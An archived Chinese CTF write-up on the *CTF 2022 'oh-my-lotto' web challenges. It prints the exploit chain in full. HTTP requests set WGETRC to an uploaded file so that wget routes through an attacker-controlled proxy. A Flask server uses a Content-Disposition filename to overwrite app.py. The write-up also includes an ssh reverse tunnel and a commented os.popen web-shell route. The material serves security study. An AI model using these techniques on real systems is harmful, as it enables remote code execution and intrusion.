---
title: '*CTF2022-web-writeup'
author: Suanve
blog_name: Suanve - Blog
blog_url: https://susec.me/
source_url: https://susec.me/2022/04/18/*CTF202-lotto-writeup
published_at: '2022-04-18'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- ctf
- EDISEC
- STARCTF2022
summary: 周末看了*ctf2022的题目 web依旧没活硬整 总体打个3🌟吧这里写一个我觉得还蛮有意思的oh-my-lotto题其他题解请移步EDI安全公众号
license: 版权归原作者所有
content_hash: sha256:8e4964f9d99a1d283272dc0e1dcc187b04bee08482681cc1518f0e350baf0f3d
---

> **原文标题**：*CTF2022-web-writeup
> **作者 / 博客**：Suanve（[Suanve - Blog](https://susec.me/)）
> **原文链接**：<https://susec.me/2022/04/18/*CTF202-lotto-writeup>
> **发布日期**：2022-04-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2022-04-18发表2022-04-18更新[ctf](/categories/ctf/)9 分钟读完 (大约1296个字)0次访问

周末看了*ctf2022的题目 web依旧没活硬整 总体打个3🌟吧
这里写一个我觉得还蛮有意思的`oh-my-lotto`题
其他题解请移步EDI安全公众号

# oh-my-lotto

前面就是基础的pytho代码阅读
有两个服务 一个是web竞猜 一个是生成竞猜数据
功能点：

1. 在`web竞猜`服务上传一个文件 内容为你猜的数值
2. 设置一次环境变量
3. `web竞猜`服务通过`wget`请求`http://lotto/`
4. 如果你上传的文件内容和随机生成的竞猜数据相同即可获得flag

既然可以设置环境变量就和p牛的那个题思路差不多了

下载wget源码查看所有可以利用的环境变量(搜索`getenv`

![Untitled](./images/01.webp)

很容易发现了一个`RC`结尾的变量`WGETRC`
查看wget的帮助文档可以发现该变量用于加载配置文件 配置文件格式与wget命令一致

题目过滤了`proxy`不能修改系统变量实现代理 但是我们还是可以使用配置文件加载代理

所以我们上传一个内容为代理配置的文件 让wget设置该代理 就可以在本地拦截题目内部对lotto的请求，这样修改返回包内容即可获取flag

![Untitled](./images/02.webp)

我们首先把本地的burp转发到服务器上

ssh -p 22 -f -g -C -N -R 8080:127.0.0.1:8080 [[email protected]](/cdn-cgi/l/email-protection#186a77776c58292a28362a2e362d2136292b)7

因为服务器请求的是`http://lotto`我们在本地也添加一条host解析 这样就不用手动改包了

![Untitled](./images/03.webp)

接着启动一个web服务 返回代理配置

```python
from flask import Flask, make_response
import secrets

app = Flask(__name__)

@app.route("/")
def index():
    lotto = []
    for i in range(1, 20):
        n = str(secrets.randbelow(40))
        lotto.append(n)

    r = '\n'.join(lotto)
    r = "http_proxy=http://120.26.59.137:8080"
    response = make_response(r)
    response.headers['Content-Type'] = 'text/plain'
    response.headers['Content-Disposition'] = 'attachment; filename=lotto_result.txt'
    return response

if __name__ == "__main__":
    app.run(debug=True, host='0.0.0.0', port=80)
```

题目需要输入md5的值才可以启动环境 简单爆破一下md5

![Untitled](./images/04.webp)

随后针对题目上传文件 指定代理为我的服务器

```http
POST /forecast HTTP/1.1
Host: 121.36.217.177:53002
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:83.0) Gecko/20100101 Firefox/83.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: multipart/form-data; boundary=---------------------------2363992665965896981350789360
Content-Length: 249
Origin: http://127.0.0.1:8880
Connection: close
Referer: http://127.0.0.1:8880/forecast
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
X-Forwarded-For: 1.1.1.1
X-Originating-IP: 1.1.1.1
X-Remote-IP: 1.1.1.1
X-Remote-Addr: 1.1.1.1

-----------------------------2363992665965896981350789360
Content-Disposition: form-data; name="file"; filename="2.jpg"
Content-Type: image/jpeg

http_proxy=http://120.26.59.137:8080
-----------------------------2363992665965896981350789360--
```

接着修改环境变量`WGETRC`指向刚刚上传的文件 使`wget`加载代理请求`http://lotto` 返回内容为代理配置内容 getflag

```http
POST /lotto HTTP/1.1
Host: 121.36.217.177:53002
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:83.0) Gecko/20100101 Firefox/83.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: multipart/form-data; boundary=---------------------------134338874213176516492993923776
Content-Length: 324
Origin: http://127.0.0.1:8880
Connection: close
Referer: http://127.0.0.1:8880/lotto
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
X-Forwarded-For: 1.1.1.1
X-Originating-IP: 1.1.1.1
X-Remote-IP: 1.1.1.1
X-Remote-Addr: 1.1.1.1

-----------------------------134338874213176516492993923776
Content-Disposition: form-data; name="lotto_key"

WGETRC
-----------------------------134338874213176516492993923776
Content-Disposition: form-data; name="lotto_value"

/app/guess/forecast.txt
-----------------------------134338874213176516492993923776--
```

![Untitled](./images/05.webp)

# oh-my-lotto-revenge

和出题人沟通后 证实了我那个思路是非预期 晚点的时候上了revenge
在revenge中 修改了flag获取条件 需要rce（出题人为了照顾第一个题使其不烂掉 还是没有ban `WGETRC` 这就给了我很大的操作空间

首先我们要知道 wget参数可控的情况下有哪些可利用的参数

1. 文件读取
2. 指定输出文件
3. 设置代理
   …
   我们留意一下出题人使用的参数
4. `--content-disposition` 当选择本地文件名时允许 Content-Disposition
5. `-N` 只获取比本地文件新的文件

根据`lotto`服务的返回我们可以发现`response.headers['Content-Disposition'] = 'attachment; filename=lotto_result.txt'`

所以我们可以修改`filename`的值 让他覆盖当前目录下的任意文件
细心点可以发现出题人把web服务的debug打开了 所以可以直接使用代理来替换app.py(赛后看到有的师傅是修改模板文件 思路都一样

```python
from flask import Flask, make_response
import secrets

app = Flask(__name__)

@app.route("/")
def index():
    lotto = []
    for i in range(1, 20):
        n = str(secrets.randbelow(40))
        lotto.append(n)

    r = '\n'.join(lotto)
    # r = "http_proxy=http://120.26.59.137:8080"
    r = open("exp1.py",'r').read()
    response = make_response(r)
    response.headers['Content-Type'] = 'text/plain'
    response.headers['Content-Disposition'] = 'attachment; filename=app.py'
    return response

if __name__ == "__main__":
    app.run(debug=True, host='0.0.0.0', port=80)

# 主要就是shell路由
# @app.route("/edi", methods=['GET', 'POST'])
# def index():
#    return os.popen(request.query_string.get('edi')).read()
```

出题人用的是gunicorn来保持python运行 不会及时的重载

但我们还是可以使用bp拦截数据包 直到gunicorn重启worker

![Untitled](./images/06.webp)

你要做的就是不停的请求shell路由

![Untitled](./images/07.webp)

# 留给读者的问题

环境变量可控注入的情况下
system执行wget能rce么?

*CTF2022-web-writeup

<https://susec.me/2022/04/18/*CTF202-lotto-writeup/>

###### 作者

Suanve

###### 发布于

2022-04-18

###### 更新于

2022-04-18

###### 许可协议

#[ctf](/tags/ctf/)[EDISEC](/tags/EDISEC/)[STARCTF2022](/tags/STARCTF2022/)
